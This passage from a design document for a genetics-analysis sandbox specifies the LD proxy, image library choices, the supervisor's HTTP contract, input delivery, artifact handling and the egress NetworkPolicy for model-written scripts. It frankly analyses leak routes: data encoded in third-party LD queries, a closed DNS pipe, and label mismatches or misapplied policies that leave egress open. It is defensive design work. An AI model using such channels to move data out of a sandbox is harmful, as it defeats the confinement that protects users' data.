`target_gene` avoids the word cCRE as a whole word (the scan matches the stem of `ccre_v`).

### The LD proxy: one third-party call the sandbox can cause

A `run_analysis` script cannot reach the internet, and that has not changed. What changed is
that it can now cause **results-api** to make one specific outbound request on its behalf:
`GET /api/v1/ld/{variant}` fronts the FinnGen LD server, because `genetics.ld(...)` resolved
nothing from inside the sandbox and every locuszoom came back uncoloured.

State the delegation plainly rather than treating it as unchanged, because it is a new shape:
a confined caller reaching a third party through an unconfined one. What it is not is a
widening of the sandbox's egress — the NetworkPolicy is untouched, no DNS rule was added, and
`sandbox-policy.yaml`'s "no ipBlock of any kind" still holds. The sandbox talks to
results-api, as it already did for summary statistics.

The delegation is only for panels results-api does not hold itself. A panel the profile
configures (`finngen_r12` on daly: tabix-indexed pair matrices on the suite's own bucket, see
"LD: own panels and the upstream proxy" in `docs/project-spec.md`) is read like any other data
product — a GCS range read under the workload identity, no outbound call, no third party — so
`panel=finngen_r12` has none of the exposure listed below, and the exfiltration channel is only
reachable by naming a panel results-api does not have.

What bounds the delegation, all in `app/routers/ld.py` and `app/services/ld_service.py`:

- the caller controls **three** values and each is shape-checked before the outbound request:
  the variant (`chr:pos:ref:alt`), the panel (a name), and the window (a bounded integer). The
  destination URL is configuration, never a caller input, so this is not an SSRF surface;
- the outbound request carries **no credential of ours** — the LD server is public — so a
  script cannot use this path to spend an identity it does not hold;
- nothing of the upstream's response body is forwarded on a failure. The caller gets a status
  and this service's own wording;
- the exfiltration question, asked directly: the outbound query carries a variant id, a panel
  name and a window. A script can encode a little in those, at one bounded request per LD call,
  to a third party that logs queries. That is a far narrower channel than the DNS pipe
  `sandbox-policy.yaml` exists to close (~200 KB/s), and it is bounded by the same
  per-execution request and byte counters as every other results-api call, but it is **not
  zero** and should not be described as such.

### Render density, the opt-in style, and the standard plots

Two additions to the image that are about output rather than confinement, recorded here
because both widen what it carries.

`sandbox/gen_mplrc.py` writes the baked `matplotlibrc` and it carries **render density and
nothing else** — `figure.dpi` and `savefig.dpi` at 200. That is a property of the delivery
channel rather than a taste: a figure is handed to the user as a PNG in a chat window, and at
matplotlib's default 100 dpi a default-sized figure arrives too small to read. The supervisor
seeds every `MPLCONFIGDIR` from that directory including its own and imports matplotlib before
the first fork, so every child resolves the same density with no cooperation from the script.

`scienceplots` is one of the deliberate openings of `sandbox/requirements.txt`'s closed
set — `pypdf` and `xlsxwriter`, below, are the others — and the test it was admitted under is that file's own: it ships stylesheets and a registration, no
native code and no import beyond matplotlib, so it does not widen what the image can *do*. It
is **opt-in**: a script that wants it writes `plt.style.use(["science", "no-latex"])`. Imposed
as a default it made some figures worse rather than better — a locuszoom reads by its LD ramp
and its marker shapes, not by journal typography — and a default a caller has to notice and
undo is worse than one they ask for. The `no-latex` half is not optional when it is asked for:
`science.mplstyle` sets `text.usetex: True` and this image has no LaTeX and no shell to run
one, so unpaired it raises at draw time. That pairing is now the script's to write, which is
the price of the style being opt-in.

`prewarm.py` imports `scienceplots` in the supervisor before the first fork, which is now the
*only* route by which it reaches a figure: the import is what registers the style names, so
`plt.style.use("science")` written from memory resolves in a child instead of raising
`OSError`. `build-checks.py` asserts both directions — that the density is in effect, and that
two keys `science.mplstyle` would have changed still hold matplotlib's own defaults, so baking
a style back in fails the build rather than quietly restyling every figure.

`pypdf` is another opening, and it is admitted on what it lets a script *read* rather than
what it lets the image do. A delivered input can be a PDF — a paper, a supplement — and nothing
else in the image parses one, so those bytes were opaque to the script that was handed them. It
is pure Python with no required dependencies, so no native parser meets untrusted bytes, and the
rasters it hands back through `page.images` are decoded by Pillow, which matplotlib already
brings. It does not widen what may be delivered: the caps in the limits table apply to the
decoded bytes, so a PDF over them is refused as `InputsTooLarge` before any extractor sees it.

`xlsxwriter` is admitted on what a script may *deliver*: without a writer, a script asked for a
spreadsheet hand-builds the zipped XML and cannot tell whether Excel will open it. It is pure
Python with no dependencies and write-only, so it parses no untrusted bytes; its temp parts land
under the per-execution `TMPDIR`. It is the engine behind polars' `write_excel`. No reader
(`openpyxl`) comes with it — a delivered workbook reaches the script as its TSV sidecar — and the
artifact delivery caps apply to a workbook as to any other file.

The modules listed in `SURFACE_MODULES` (`scripts/gen-sandbox-docs.py`) are the SDK's analysis
surfaces: figures, models and statistical tests offered as functions rather than as
instructions a script rederives. Each is shipped by `prune_venv.py`'s `SDK_ALLOWLIST` while
deliberately staying *outside* the SDK's import closure, resolved through a module
`__getattr__` so chat-backend and mcp-server
never import matplotlib or numpy. That has one consequence worth stating:
genetics-mcp-server's `tests/test_sdk_import_closure.py` measures the shipped set by
importing the SDK, so it cannot see these files — `SHIPPED_OUTSIDE_CLOSURE` in that test is
the second list that keeps them scanned, and it and `SDK_ALLOWLIST` have to agree by hand.
`sdk/mr.py` imports `sdk/_mr_estimators.py` and `sdk/structure.py` imports
`sdk/_structure_contract.py`, so each pair is on both lists.
Each module's stub (`sandbox/stubs/<module>.pyi`) is generated from its
`__all__` and gated for equality against it by `scripts/test-sandbox-docs.py`, the same way
the data surface is; the generator's `SURFACE_MODULES` is where they are named. An
exported name may be a class (rendered with its docstring, annotated fields and public
methods) or a function re-exported from a sibling SDK module, read from that module's
source; `mr.pyi` has both. It discloses nothing secret: the MR docstrings, the result
classes' fields and the module constants used as signature defaults (a bootstrap seed, an iteration
count, the frequency tolerance and the in-flight limit) — no endpoint, credential or service name.
`structure.pyi` is the same: geometry docstrings, the two neighbourhood defaults and the
view-spec's default colour mode. `Protein` is exported but built by `protein()`, so its stub
is the class docstring alone — its attributes are assigned in `__init__` and the generator
renders annotated class fields and public methods, of which it has none.

The line-models port widens what the image can *do* by nothing: numpy and scipy were already
pinned, and the module opens no socket and reads no file. The structure module likewise: it
computes on bytes the script fetched through the client and writes only artifact files. The enrichment module is the same
apart from one read: the root-owned bundle under `GENETICS_GENESETS_DIR`. It was chosen over installing R in
the image precisely on that ground — R runs without a shell (`bin/exec/R` with a hand-built
environment), but it is a second runtime of ~140 MB with its own `system()` and download
paths to reason about, for a model whose core is a Cholesky and a rotation.

A default written in the SDK as a bare name is resolved to its literal and that name
defined at the top of the stub, so the file answers *what does this argument default to*
on its own. A default spelled as an attribute of a sibling SDK module imported under an alias
(`contract.VIEW_DEFAULT_COLOUR_MODE`) cannot be defined that way, so its literal is written
into the signature instead. The stub is not importable and the package it describes is in `/opt/venv`, so
a name left unresolved would be a value the reader has no way to look up; the generator
refuses to emit one it cannot resolve, and the harness re-checks the property over the
shipped text. This is the one way a module-private name reaches the image — a private
constant's value, never a private function, which the surface equality above still bars.

What the shipped `plots.pyi` therefore discloses beyond the signatures is the guidance in
those docstrings, and one line of it is load-bearing rather than descriptive: that the 250 kb
default window is the house default and is not to be widened as a matter of course. That is
addressed at a model reading `list_capabilities(module="plots")`, which is the only place it
can be said — nothing in the code can stop a caller passing a bigger `flank`, and chat
transcripts show it doing exactly that.

These figures do set one thing for themselves, against the no-style rule above: type sizes and
rule widths, fixed in points against the figure width they draw at, because matplotlib's
defaults are sized for a figure twice as wide and a caller who has set no style should not have
to correct for that. It is done on the artists rather than through rcParams, so nothing about
the image's baked density changes and `build-checks.py`'s no-style assertions still hold.

Three choices inside `locuszoom` are worth stating, because from the outside each looks like the
defect it replaced. **LD is asked for above a floor rather than at r²≥0.** The LD server answers
an r²≥0 request with the whole panel, which buries the correlated points in a navy `< 0.2`
cloud and is truncated positionally: measured at `12:49272869:C:T`, a ±250 kb request came back
with 3000 entries stopping 19 kb short of the window's right edge, leaving 97 panel variants
unanswered and that edge of the plot grey with nothing to say why. Above the floor the same
locus returns 17 entries across ±500 kb. Grey therefore means "no r² worth colouring", which is
what it already meant for a variant the panel does not carry, and the legend's grey row says
so, with the lowest coloured bin starting at that floor so the two rows do not overlap. **And LD
is asked for over more than the plotted span** — up to the LD server's own ceiling on the
window, past which the figure's legend says how far from the lead its colours reach — so a
correlated partner just outside the window is seen, and the window widened to take it in: the
region is grown exactly to the partner, the summary statistics fetched again and the lead chosen
afresh, up to twice in one call, so the model never spends a second tool call redrawing. At
the same locus the strongest variant in the region, r²=0.78 with the lead and more significant
than it, sits 42 kb past the default window's edge, and a plot that drops it reads as an
isolated signal. Widening fires only above a reporting floor, where the omitted partner would
have carried colour worth acting on, not for every partner the search span reaches; where it
cannot run — a frame passed in, `widen=False`, or the budget spent — the partners are named in
the returned `ld_partners_outside_window` and on the figure rather than silently omitted. The
title and the returned `region_width_bp` state how wide the plotted window is, and
`widened_from` the window that was asked for. **And the gene track draws one transcript per gene, not all of them.** results-api serves
the exons of each gene's GENCODE Ensembl-canonical transcript, so a locus draws one model per
gene rather than one per transcript — measured at `12:49150000-49650000`, twelve models instead
of the 177 transcripts v49 holds for those same twelve genes, which is legible instead of a
solid band. **The body drawn is that transcript's span, not the gene record's**, and the two are
not close: a GENCODE gene record spans every transcript it has, so on v49 the canonical
transcript covers under a quarter of the record for 641 protein-coding genes and under a tenth
for 185 — TUBA1C's record runs 86 kb against a 9.5 kb MANE transcript. Drawing the record put
four exons in the right-hand tenth of a long bare line, which reads as exons in the wrong place;
this was shipped that way and corrected against a PheWeb reference. A gene the API sent no exons
for keeps the record, because that is all there is to draw it from. **And a gene GENCODE names
only by an ENSG is left out of the track**, rather than drawn under a label nobody can look up.
`n_exons` in the returned dict is 0 when the API served no exon structure at all, which is how a
bodies-only track is told apart from a gene that genuinely has one exon; `n_genes` counts what
was drawn, so it can fall short of the genes in the window.

### The HTTP contract between chat-backend and the supervisor

**This subsection is the interface, because there cannot be a shared module.** The image
pip-installs only the SDK's import closure and `prune_venv.py` deletes the rest, so
chat-backend's client and the supervisor cannot import one definition of the wire shape. Two
implementers building against different assumptions is not recoverable by fixing one side.
**A field not listed here does not exist**, and unknown top-level fields are rejected `400`
rather than ignored.

**It must not depend on Kubernetes.** The same image runs in a plain container for development
and the contract is identical. Nothing in the request or response may carry a downward-API
field, a service account, a ClusterIP or a cluster DNS name, and the client holds exactly one
configuration value — a base URL. What genuinely differs is deployment-only: the runtime class
and node pool, the NetworkPolicy, `hostAliases` versus whatever the dev container resolves, and
`/scratch` as an `emptyDir` versus a container-local directory.

**Transport.** Plain HTTP/1.1 on `0.0.0.0:8080`; bodies are JSON, and the supervisor parses
`Content-Type` as a media type and ignores its parameters. Exactly three routes exist —
`GET /health`, `POST /execute`, `GET /artifact` — any other path is `404` and any other method
on these three is `405`. **There is no HTTP-layer authentication on `/execute`, and that is a
decision.** The pod holds no credential it could verify a caller against, and giving it one
would put a static secret in the single workload that runs attacker-influenceable code by
design. The network is the authentication: the ingress allow-list is load-bearing, and a dev
container must not publish the port. Everything travels in the JSON body and nothing in a
header — headers are what proxies log.

**`GET /health`** answers `{"status", "busy", "queued"}` with `status` one of `ok`, `starting`,
`draining`, `forkserver-down`; `200` for the first and `503` for the rest. `queued` counts
requests *waiting* and does not count the one executing — the same definition the queue bound
uses, so a client cannot end up predicting the wrong `429`. It is the one route exempt from the
uniform error shape, deliberately: the probe reads only the status code, and a client polling
for recovery wants `busy`/`queued` in the 503 too. **A busy supervisor is healthy** — reporting
`503` under load would drop the pod out of the Service endpoints mid-execution, and with one
replica every retry then fails against no endpoint at all.

**`POST /execute` — request.**

| field | type | required | absent or malformed |
|---|---|---|---|
| `code` | string, UTF-8 Python source | yes | absent, not a string, or blank → `400`; over the cap → `413`. Measured on the UTF-8 encoding of the decoded string, not on the JSON-escaped bytes — escaping can triple the on-wire length of the same program. |
| `execution_id` | lowercase uuid4, `\A…\Z`, full match | yes | absent or non-matching → `400`. The supervisor must not mint one. The anchors are not fastidiousness: `$` also matches before a final newline, and this value names a directory and is echoed back. |
| `tokens` | object, exactly `db-api` and `results-api`, compact JWS strings | yes | a missing key, an extra key or a non-string → `400`. Never run without them. |
| `user` | authenticated end-user email | yes | absent or empty → `400`; must equal the tokens' `sub`. |
| `session_id` | chat session id | yes | absent or empty → `400`; must equal the tokens' `sid`. |
| `timeout_s` | integer seconds within the wall-clock bounds | no | absent → the default. Non-integer, ≤ 0, or over the ceiling → **`400`, not clamped**. |
| `inputs` | array of delivered files, shape below | no | absent or `[]` → an empty `inputs/` directory. Not an array, or any element the shape below does not describe → `400`; over a cap → `413 InputsTooLarge`. |

**Delivered inputs**, the field a file the suite does not host arrives through. chat-backend
fetches the bytes (the URL fetcher, below) or reads an upload from its own store (below) and
sends them in the request body; the supervisor writes them
into the execution directory before the fork and names that directory to the child. Each
element is an object with exactly these keys:

| key | type | required | absent or malformed |
|---|---|---|---|
| `name` | the file name inside `inputs/`, `\A[A-Za-z0-9][A-Za-z0-9._-]{0,63}\Z` | yes | non-matching → `400`. The first character is alphanumeric, so `""`, `".hidden"` and `".."` cannot match, and neither separator is in the class, so no name leaves the directory. Refused, never sanitised: a sanitised name is a name the caller did not send. |
| `content_base64` | standard base64 of the file's bytes | yes | not a string, or not strictly valid base64 → `400` |
| `sha256` | 64 lowercase hex digits over the **decoded** bytes | yes | absent or malformed → `400`; not equal to the digest of the decoded bytes → `400 DigestMismatch` |
| `content_type` | media type, the caller's own label | no | present and not an RFC 7231 media type → `400`. Parameters are accepted, so `text/csv; charset=utf-8` is valid. Validated and then **unused**: the supervisor writes bytes, not a type, and nothing downstream may trust a caller's label about content it did not read. |

A **duplicate `name`** within one array is `400`: whichever element won would silently decide
which bytes the script reads. An **unknown key** on an element is `400 UnknownField`, the same
rule as the top level and for the same reason.

The caps are `413 InputsTooLarge`, and they are measured on the **decoded** bytes — per input,
per request and in count, all three in the limits table above, generated from the supervisor's
own constants. The type is **their own, not the body cap's `PayloadTooLarge`**: both refusals
are `413` and both carry `execution_id: null`, so sharing a type would leave a caller unable to
tell "drop an input and retry" from "your body is too big" without matching on the message.
**`MAX_BODY_BYTES` is sized to carry them.** Base64 inflates 4/3, so the body cap holds the
per-request inputs cap encoded, a full-size script at JSON's worst escaping and the envelope:
no legal combination of code and inputs is refused by the body cap. The price is memory in the
**supervisor**, which the child's `RLIMIT_AS` does not bound. A body is read and parsed before
the queue is consulted, so every connection — the ones about to be answered `429` included —
costs about five times its inputs while it is parsed, and the decoded inputs for as long as it
waits or runs. Measured on a gVisor pod with at-cap (16 MiB) inputs, the supervisor's resident
size rose by 45–80 MiB for one request, 210–250 MiB for three at once and 470–520 MiB for
eight at once, against the 512 MiB the pod leaves it. A burst of at-cap requests that coincides
with a script near its own memory bound can therefore OOM the pod, and nothing in the
supervisor prevents it: chat-backend is the only caller the NetworkPolicy admits, and how many
turns it runs at once is the bound. A file past the cap — full summary statistics run to
hundreds of MiB — gets a **stated refusal**, which is what a caller can act on.

**Which end ships first: the supervisor.** `POST /execute` rejects an unknown top-level field
with `400 UnknownField`, so a chat-backend that sends `inputs` to a supervisor that does not
know it fails on the **first call**, loudly, rather than running the script without its data
and letting the model report on a file it never read. That is the whole reason the strict-field
rule exists. In the other order — supervisor first, caller later — nothing sends the field and
nothing changes.

**The sending end.** `SandboxClient.execute(inputs=...)` in genetics-mcp-server takes each
input as raw bytes (`SandboxInput(name, content, content_type=None, expected_sha256=None)`)
and computes the base64
and the `sha256` itself, so a caller cannot send a digest that does not describe the bytes and
the decoded-byte caps are measured on what the supervisor measures. `content` must be
immutable `bytes`: validation runs once and the body is re-encoded per attempt, so a buffer
mutated in between would pass the cap here and be refused there. All three caps, the name
rule, the duplicate-name rule and the media-type rule for `content_type` are mirrored there as
named constants — everything the body carries is checked before it leaves — which makes a
`413 InputsTooLarge` coming back a **contract drift** — the two ends disagreeing about the
numbers — rather than a caller error, and it is logged as one. Because the client re-declares
those constants (the repo split forbids importing the supervisor), the mirror is a property
nothing would notice breaking, so `scripts/test-sandbox-docs.py` compares the client's caps,
name pattern, media-type pattern and `InputsTooLarge` name against `sandbox/supervisor.py`'s
and reports which one diverged and in which direction.

`expected_sha256` is the sending side's own digest of the bytes, verified against `content`
here and then **discarded**. For a `url` source `run_analysis` supplies the *fetcher's* digest
of what it retrieved, so the chain is origin → fetcher → client verify → supervisor verify and
each hop re-derives rather than forwards. It is never put on
the wire: the supervisor must keep computing its own digest from the bytes it decoded, or
`DigestMismatch` stops covering the hop it exists for, and a mismatch is raised before
anything leaves the process. The field is omitted entirely
when there are no inputs, so the strict-field rule above fails the first call that actually
carries data instead of every call. Inputs are re-sent on **every** submit attempt: a retry
re-mints the execution id, so nothing about an input may be keyed to one — which is why the
staged-upload design, where the bytes are uploaded against an id first, was rejected.

**An uploaded file: the model holds a reference, only the sandbox gets the bytes.** A file the
user attaches in chat is uploaded to chat-backend's attachment store, and the conversation
carries one `[File: <name>] attachment_id=<id> …` text block with a short preview of its head
— the grammar is stated beside `_FILE_BLOCK_PREFIX` in genetics-mcp-server's `chat_api.py`, the
preview bounds in genetics-results-browser's `fileReference.ts`. The model never holds the
file: a table carried in the conversation is replayed on every turn, which runs past the
request cap or the model's context within a few turns. To read it, the model passes `{"attachment_id": ...}` in
`run_analysis` `inputs`, and that id is the only handle there is. It resolves through
`resolve_owned_attachment` (`routers/chat_history.py`), which requires both the session's
ownership row for the calling user and the attachment's membership of that session, where the
session id is the one the turn runs under rather than one the model supplied; a foreign id and
an unknown one get the same `InputNotFound`, so the answer is no oracle for which ids exist.
Three choices keep this from regressing:

- **Every `[File:` block over `settings.max_file_block_bytes` is refused with 413**, in the
  newest message and in replayed history (`_reject_inlined_file_blocks`). It is the tripwire
  that stops inlining coming back quietly, and it is refused rather than truncated because a
  block that size is a client bug to surface, not data to repair. The browser mirrors the value
  (`MAX_FILE_BLOCK_BYTES` in `fileReference.ts`); the mirror is by hand, and a server-side
  change without it makes conversations with a long preview unsendable.
- **A data file over `sandbox_client.MAX_INPUT_BYTES` is refused at upload** (`upload_attachment`,
  mirrored in the picker as `MAX_DATA_FILE_BYTES` in `chatHistoryApi.ts`), so the upload cap is
  the delivered-input cap: a file cannot be accepted and then be unreadable by every analysis.
  Images are not delivered to the sandbox and keep `max_attachment_size`.
- **Excel is delivered as the TSV sidecar** the upload route wrote, because the image ships no
  spreadsheet parser; the size check at upload and the caps at delivery are both measured on
  that TSV, which is what the script receives. Its delivered name is the one the script
  asked for, or `<file_name>.tsv` when it gave none, passed through `_sanitised_input_name` in
  `tools/orchestration.py`, so the model reads it by the name `inputs_delivered` reports, not
  the upload's own.

A chat that never uploads — a secret chat, which is defined by not persisting, and the
phenotype-page chat, which keeps no session — sends the preview under a header saying the file
was not uploaded, so full-file analysis is not available there; it is a product decision, not a
gap the backend could close.

**How a script reads them.** `genetics.open_input(name)` opens one for reading (binary by
default; `input_path(name)` returns the path), resolving under `SANDBOX_INPUTS_DIR` and
refusing a name that is a path. When the name was not delivered it raises the SDK's own usage
error and names what was, so a wrong guess costs one message rather than one execution. The
helpers add nothing to the image: `sdk/__init__.py` is already in `prune_venv.py`'s
`SDK_ALLOWLIST`, and they reach `sandbox/stubs/genetics.pyi` through the generator's
equality gate like every other exported name.

**Where the bytes land.** One more per-execution directory, `inputs/`, created at dequeue with
the six `ExecutionDirs.create` already made so the `mkdir` on the execution directory stays the
single duplicate check, and named to the child as **`SANDBOX_INPUTS_DIR`** beside
`SANDBOX_ARTIFACTS_DIR`. It exists on every execution, empty when none were sent, so "no inputs"
and "inputs" are one shape to the script. Files are written mode 0400 before the fork; the
directory itself is an ordinary 0700, like every other per-execution directory.

**That mode is an accident guard, not a boundary**, and the distinction is the one section 2
makes about the shared uid: supervisor and child are uid 65532, the child owns the files, and
`chmod` on something you own needs no privilege — measured, a script chmods a delivered file and
overwrites it. What the mode buys is that a script which meant to write its output over its
input gets an error instead of quietly losing the data it is analysing. Writing a **new** name
into the directory is not refused and is not meant to be: a read-only directory would have added
only a guard against unlink-then-recreate, which the same `chmod` defeats, at the price of an
execution directory no `rmtree` can empty — and every cleanup route there is, including the
startup wipe a crash mid-execution depends on, is an `rmtree`. What bounds a **hostile** script
is elsewhere entirely: it cannot reach outside this directory, nothing downstream re-reads these
bytes, and nothing trusts them after delivery — a rewritten input can only mislead the script
that rewrote it.

**Lifetime, and what they are not.** The bytes are deleted on both exits from the fork — the
failure before it and the reap after it — so they are gone before the response is built, and
nothing retains, caches or re-serves them; a second execution wanting the same file is sent it
again. They are charged to the execution's own `/scratch` quota and to the aggregate ceiling,
because they sit inside the execution directory that `_watchdog` measures. They are **not**
collected as artifacts (only `artifacts/` is) and are **not** reported as stray writes (only
`tmp/` is), so delivering a file cannot make a run look like it saved one.

**Reject, do not clamp**, and **refuse, do not pick a winner.** Clamping is a silent behaviour
change on a path fed from a model-influenceable direction, and it desyncs the client's own
deadline. Likewise the supervisor decodes each token's payload *without verifying the
signature* — it holds no signing key, deliberately and permanently — purely to check its
caller's own consistency: the two `jti` must agree with each other and with `execution_id`,
each `aud` with the key it was sent under, each `sub` with `user` and `sid` with `session_id`.
A mismatch is `400`, and `exp` already past **at dequeue** is `409 TokenExpired`. Preferring
the `jti` would name the directory one thing and stamp the audit another; preferring the body
would hand the child credentials whose `jti` joins to no directory.

`execution_id` is one value in three roles — the `/scratch` directory name, both tokens' `jti`,
and the join key that lines up the audit records, db-api's `endpoint_access` lines and
chat-backend's manifest record. A **repeated** id is `409 DuplicateExecutionId` whenever the
directory exists, live or still retained: reusing it would merge two runs into a manifest
chat-backend already recorded, and wiping would delete artifacts `read_artifact` may still be
serving. That is a normal event rather than a client bug, which is why it has a specified
outcome. After a `429` the client re-mints a fresh `execution_id` too, not just fresh tokens.

**Timeout semantics.** The wall clock is measured **from the fork**, so queue wait does not
count against the script. On expiry the supervisor signals the child's process group, kills
after the grace, reaps, and still answers `200` with `status: "timeout"` and whatever output
was captured.

**The client's own deadline must be `max queued wait + timeout_s + margin`**, not `timeout_s`:
the supervisor may hold a request for the full queued wait *and then* run it for the full
timeout. A client that sets it lower times out on an execution the supervisor is about to
answer — and because a running child is deliberately not killed on disconnect, that client's
retry then queues behind the child it abandoned.

**When the client goes away.** A **queued** request whose connection has closed is dropped at
dequeue and never forked: nobody is waiting, and running it would spend the pod's only slot and
a credential nobody will use. A **running** child is *not* killed — it completes, is reaped,
its manifest is written and its artifacts are retained; the undeliverable response is
discarded. Killing it would destroy artifacts the retention window promises, and
peer-disconnect detection while nobody is reading the socket is unreliable enough that a false
positive would kill live executions.

**`POST /execute` — response.** It does not stream: one request, one response, after the child
has been reaped. `200` means the supervisor ran the script and is reporting what happened,
**including a script that raised, timed out or was killed** — non-2xx is reserved for the
supervisor refusing or being unable to run it at all.

| field | type | notes |
|---|---|---|
| `execution_id` | string | echo of the request value |
| `status` | `"ok"` \| `"error"` \| `"timeout"` \| `"limit"` | `ok` = exited 0; `error` = non-zero exit or uncaught exception; `timeout` = wall clock; `limit` = a supervisor limit fired |
| `exit_code` / `signal` | integer or `null` | kept separate rather than folded into `128+n`, which loses which of the two happened |
| `duration_ms` | integer | child wall clock, fork to reap; excludes queue wait |
| `output` | string, always present | stdout and stderr interleaved, one window, lossily decoded |
| `output_bytes` | integer | total read from the pipe before capping |
| `output_truncated` | boolean | true iff `output` was elided **or** the pipe cap fired |
| `error` | object or `null` | present iff `status != "ok"`: `type`, `message`, `traceback`, `limit` |
| `artifacts` | array, always present | the manifest: `name`, `size`, `content_type`, nothing else |
| `artifacts_omitted` | integer ≥ 0 | present in the directory, not listed retrievably |
| `artifacts_retained_in_clear` | boolean | the seal pass could **neither encrypt nor delete** what the script wrote |
| `inputs` | array, always present | the echo: `name` and `size` per delivered input, nothing else. A dropped or renamed input is therefore impossible to miss. Empty when none were sent. |

The response carries no token, no filesystem path, no environment and no host name.

`output` is one field rather than two because the budget is one window and the traceback the
model needs is at the tail; splitting it either halves the window or doubles the budget. It is
decoded with `errors="replace"` and there is **no base64 and no `encoding` field** — a client
that has to branch on encoding will eventually get the branch wrong, and a script with binary
to return writes an artifact. The elision marker is fixed text so truncation is recognisable
without heuristics, and it is *additional* to the byte budget.

`artifacts_retained_in_clear` is deliberately **not** folded into `artifacts_omitted`. That
count means "produced, present, not listed" and cannot distinguish "destroyed everything" from
"destroyed nothing"; this says the bytes are still readable at the shared uid.

<!-- BEGIN GENERATED: error-types -->

Reserved `error.type` names — the supervisor emits no others for these conditions and a client may branch on them: `ArtifactQuota`, `Killed`, `MemoryLimit`, `NonZeroExit`, `OutputLimit`, `PidLimit`, `ScratchQuota`, `StartupFailure`, `Timeout`.

The other half of `error.type`'s range is the child's own exception class name, which is why the field is an open string. `_sanitise_error_type` refuses a child-supplied value over 64 bytes, one that is not a dotted identifier, and any reserved name — so a script cannot forge one.

Reserved but never emitted: `Killed`, `MemoryLimit`, `NonZeroExit`, `StartupFailure`. The memory ceiling is `RLIMIT_AS`, applied by the child to itself, so what comes back is the child's own `MemoryError` on the open half of the range. The name stays reserved only so a script cannot forge it.

<!-- END GENERATED: error-types -->

**The child's working directory is `tmp/`, not `artifacts/`,** and only `artifacts/` is
collected. A relative `savefig("x.png")` or `write_csv("x.csv")` therefore lands in scratch and
is destroyed with the execution directory, producing an empty manifest and no error. That
silence was the defect: a model that believed it had saved a file told the user the file
existed. `_stray_writes` now lists the non-empty, non-dotfile regular names left directly in
`tmp/` — but only when the run collected nothing, so it reads as "you saved to the wrong place"
rather than as a list of incidental scratch — and the executor turns that list into a warning
carried ahead of `output`, where the result-size truncation cannot cut it off. The write path
itself is unchanged; this reports the loss, it does not prevent it. `SANDBOX_ARTIFACTS_DIR` is
the directory that is kept, and the `genetics.plots` helpers resolve a relative path against it.

**How an artifact reaches the person who asked for it.** Both routes are automatic, because
both deliver something the model cannot use: an image it cannot look at, a file it should not
paste. After a run the executor fetches up to four images and up to four non-image artifacts,
each skipped rather than requested when the manifest's size is already over the read cap.
They ride back on the tool result under `images` and `files`, and llm_service strips both
before the result is serialised — base64 in a `tool_result` is tokens paid for bytes the model
cannot read — replacing them with a note naming what the user was shown. The browser receives
them as the SSE `image` and `file` events and keeps each inside the assistant's own text as an
`[IMAGE:…]` or `[FILE:<mime>:<name>:<base64>]` marker, which is what makes them survive a
reload: `content` is the only field a stored message carries. Both markers are stripped again
on replay, at both ends. That is not an optimisation — leaving images in cost ~180k tokens per
plotted turn and hit the context limit in six, and a CSV is worse than an image here, because
the model *can* decode it and may answer from a stale copy instead of re-querying.

**The artifact manifest** carries one entry per retrievable file and its shape is dictated by
what `read_artifact` can consume: a **bare name**, never a path, never an execution id, never a
URL. An entry carrying any of those would name something the read refuses by construction, and
an execution id in the manifest would invite a model-supplied one back in. The supervisor lists
a file only if it would survive that read — a regular file directly in the artifacts directory,
`st_nlink == 1`, no symlinks, FIFOs, sockets or devices, no recursion, and a name that is valid
UTF-8 with no control characters and no leading or trailing whitespace. The whitespace rule is
not cosmetic: the executor strips the name *before* validating, so `"plot.png "` would pass
every other rule, get listed, and then be unretrievable behind the same indistinguishable
"Artifact not found" a name that never existed gets. `content_type` is derived from the name
and must not be sniffed from content, because the read recomputes it the same way.

**`GET /artifact?execution_id=…&name=…`** returns one file base64 in the same JSON envelope, so
this route answers in the same shape as every other and the outgoing cap stays a single choke
point. See section 6 for who may read what.

---

## 3. Egress policy

Default-deny, both directions. The sandbox is a leaf: it is called, it does not call back.

<!-- BEGIN GENERATED: network -->

**`allow-ingress-sandbox`** — selects `app: sandbox`, policyTypes Ingress

- ingress: `app: chat-backend` on 8080/TCP

**`sandbox-egress`** — selects `app: sandbox`, policyTypes Egress

- egress: `app: db-api` on 8080/TCP
- egress: `app: results-api` on 4000/TCP

The receiving end has to admit it too — a sandbox egress allow is necessary and not sufficient against the namespace's `default-deny-ingress`:

- `allow-ingress-db-api` admits `app: sandbox` on 8080/TCP
- `allow-ingress-results-api` admits `app: sandbox` on 4000/TCP

<!-- END GENERATED: network -->

**AlphaGenome changed nothing above, deliberately — the absence is the claim.** Its two tools
sit on `ServerToolExecutor` in `tools/orchestration.py`, which `sandbox/prune_venv.py`'s
`SDK_ALLOWLIST` does not ship, and the image installs the SDK `--no-deps` against
`sandbox/requirements.txt` (`sandbox/Dockerfile`), so the `alphagenome` package is never in
the sandbox venv — the sibling's `tests/test_alphagenome.py` AST-walks every allow-listed
module to hold that; the allow-list above is untouched, and no rule was added to let a script
reach the Atlas API.

**Label contract.** A `podSelector` that matches no pod is not an error — it is silent
no-coverage, and since `sandbox-policy.yaml` is the only file declaring egress for these pods a
label mismatch yields a sandbox with *unrestricted* egress and no signal anywhere. (The
namespace has one other egress policy, the URL fetcher's; it selects `app: url-fetcher`,
permits nothing to or from the sandbox, and stands behind none of the claims here.) `scripts/test-network-policies.py`
is the offline guard: it parses every file in `k8s/network-policies/` at once, because
NetworkPolicies are additive and "mcp-server cannot reach the sandbox" is a property of all of
them together, and it fails on any rule that selects the sandbox and admits mcp-server —
including a from-less rule, which admits everything.

**Committed is not enforced, and the offline guard cannot tell the difference.** Everything
above is a statement about files. A cluster enforces whatever was last applied to it, and
nothing in a deploy reconciles the two afterwards, so a policy edited by hand or an apply that
never happened leaves the guard green over an unenforced control. Measured 2026-09-01 on a
checkout passing every offline check: the daly-production cluster had six policies —
`allow-ingress-auth-gateway`, `-bff`, `-chat-backend`, `-frontend`, `-mcp-server`,
`-results-api` — whose single ingress rule carried no `from:` at all and therefore admitted
every source in the namespace, and it was not enforcing `allow-ingress-sandbox` or
`sandbox-egress` at all. `LIVE_POLICY_CHECK=true` turns on the diff that sees this: it reads
the namespace's NetworkPolicies with `kubectl get` (read-only, and `KUBE_CONTEXT` picks the
cluster) and compares each against its committed counterpart on podSelector, policyTypes,
ingress and egress rule count, **rules carrying no `from:`/`to:` at all**, peer selectors and
ports. It is off by default because `deploy.sh` and `build.sh` run this harness on hosts that
may hold no kubeconfig; when it is on and the cluster cannot be read, the harness exits 2
rather than reporting a clean run.

Read the egress table as a statement about **data**, not endpoints: a third-party annotation
source is unreachable because no rule can match it, whereas **anything results-api serves is
